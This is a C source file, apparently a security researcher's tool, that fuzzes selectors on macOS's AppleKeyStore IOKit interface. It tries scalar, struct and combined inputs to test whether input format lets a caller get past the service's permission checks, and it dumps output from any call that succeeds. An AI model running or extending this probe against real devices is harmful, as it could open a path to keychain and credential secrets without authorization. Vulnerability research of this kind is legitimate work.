/*
 * keystore_confused_deputy.c -- AppleKeyStore confused deputy exploit probe
 *
 * The scanner found that certain AppleKeyStore selectors return different
 * error codes depending on input TYPE (scalar vs struct), suggesting the
 * permission check happens AFTER initial dispatch. This probe systematically
 * tests whether input format can bypass the permission check.
 *
 * Key targets:
 *   sel 8:  NotPermitted(no-args,scalar-1,struct-64z,struct-256r) but BadArg(scalar-4,combined)
 *   sel 9:  NotPermitted(scalar-4) but BadArg(others)
 *   sel 12: NotPermitted(scalar-4) but BadArg(others)
 *   sel 13: NotPermitted(scalar-1) but BadArg(others)
 *   sel 19: NotPermitted(ALL) — fully gated, reference baseline
 *   sel 32: NotPermitted(no-args,scalar-1,struct-64z,struct-256r) but BadArg(scalar-4,combined)
 *
 * Authorized security research tool.
 */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/time.h>
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>

static uint64_t now_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000 + tv.tv_usec;
}

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case 0: return "SUCCESS";
        case 0xe00002bc: return "BadArg";
        case 0xe00002c2: return "Unsupported";
        case 0xe00002c1: return "NotPrivileged";
        case 0xe00002be: return "NotPermitted";
        case 0xe00002cd: return "NotOpen";
        default: return NULL;
    }
}

static void test_selector(io_connect_t conn, uint32_t sel) {
    kern_return_t kr;
    printf("\n=== Selector %u ===\n", sel);
    
    /* Test with various scalar counts and values */
    printf("  Scalar tests:\n");
    for (uint32_t nscalar = 0; nscalar <= 8; nscalar++) {
        uint64_t scalars[8] = {0};
        uint64_t out[8] = {0};
        uint32_t outcnt = 8;
        
        kr = IOConnectCallScalarMethod(conn, sel, scalars, nscalar, out, &outcnt);
        const char *name = kr_name(kr);
        if (kr == KERN_SUCCESS) {
            printf("    scalar[%u] zeros: SUCCESS outcnt=%u out=[", nscalar, outcnt);
            for (uint32_t j = 0; j < outcnt; j++) printf("%s%llu", j?",":"", out[j]);
            printf("]\n");
        } else if (name) {
            printf("    scalar[%u] zeros: %s\n", nscalar, name);
        } else {
            printf("    scalar[%u] zeros: 0x%x\n", nscalar, kr);
        }
        
        /* Also try with non-zero values for interesting counts */
        if (nscalar >= 1 && nscalar <= 4) {
            for (uint32_t i = 0; i < nscalar; i++) scalars[i] = i + 1;
            outcnt = 8;
            memset(out, 0, sizeof(out));
            kr = IOConnectCallScalarMethod(conn, sel, scalars, nscalar, out, &outcnt);
            name = kr_name(kr);
            if (kr == KERN_SUCCESS) {
                printf("    scalar[%u] seq:   SUCCESS outcnt=%u\n", nscalar, outcnt);
            } else if (name && strcmp(name, "BadArg") != 0 && strcmp(name, "Unsupported") != 0) {
                printf("    scalar[%u] seq:   %s\n", nscalar, name);
            }
        }
    }
    
    /* Test with various struct sizes */
    printf("  Struct tests:\n");
    size_t sizes[] = {4, 8, 12, 16, 20, 24, 28, 32, 36, 40, 44, 48, 52, 56, 60, 64,
                      72, 80, 96, 128, 160, 192, 224, 256, 384, 512, 768, 1024, 2048, 4096};
    for (int i = 0; i < 30; i++) {
        char inbuf[4096] = {0};
        char outbuf[4096] = {0};
        size_t outsize = sizeof(outbuf);
        
        kr = IOConnectCallStructMethod(conn, sel, inbuf, sizes[i], outbuf, &outsize);
        const char *name = kr_name(kr);
        if (kr == KERN_SUCCESS) {
            printf("    struct[%zu]: SUCCESS outsize=%zu\n", sizes[i], outsize);
            /* Dump first 64 bytes */
            printf("      out: ");
            for (size_t j = 0; j < (outsize < 64 ? outsize : 64); j++)
                printf("%02x", (unsigned char)outbuf[j]);
            printf("\n");
        } else if (kr != 0xe00002bc && kr != 0xe00002c2) {
            printf("    struct[%zu]: %s (0x%x)\n", sizes[i], name ? name : "?", kr);
        }
    }
    
    /* Test with method (combined scalar+struct) */
    printf("  Method (combined) tests:\n");
    for (uint32_t nscalar = 1; nscalar <= 4; nscalar++) {
        uint64_t scalars[4] = {0};
        char inbuf[256] = {0};
        char outbuf[256] = {0};
        size_t outsize = sizeof(outbuf);
        uint64_t scalar_out[4] = {0};
        uint32_t scalar_outcnt = 4;
        
        kr = IOConnectCallMethod(conn, sel,
            scalars, nscalar,    /* scalar input */
            inbuf, 64,           /* struct input */
            scalar_out, &scalar_outcnt,
            outbuf, &outsize);
        const char *name = kr_name(kr);
        if (kr == KERN_SUCCESS) {
            printf("    method[%u+64]: SUCCESS\n", nscalar);
        } else if (kr != 0xe00002bc && kr != 0xe00002c2) {
            printf("    method[%u+64]: %s (0x%x)\n", nscalar, name ? name : "?", kr);
        }
    }
}

int main(void) {
    printf("=== AppleKeyStore Confused Deputy Probe ===\n");
    
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleKeyStore"));
    if (!svc) { printf("Service not found\n"); return 1; }
    
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) { printf("Open failed: 0x%x\n", kr); return 1; }
    printf("Opened AppleKeyStoreUserClient\n");
    
    /* Test the confused-deputy selectors */
    uint32_t targets[] = {0, 1, 3, 4, 8, 9, 12, 13, 16, 17, 19, 24, 31, 32, 35};
    for (int i = 0; i < 15; i++) {
        test_selector(conn, targets[i]);
    }
    
    IOServiceClose(conn);
    printf("\nDone.\n");
    return 0;
}
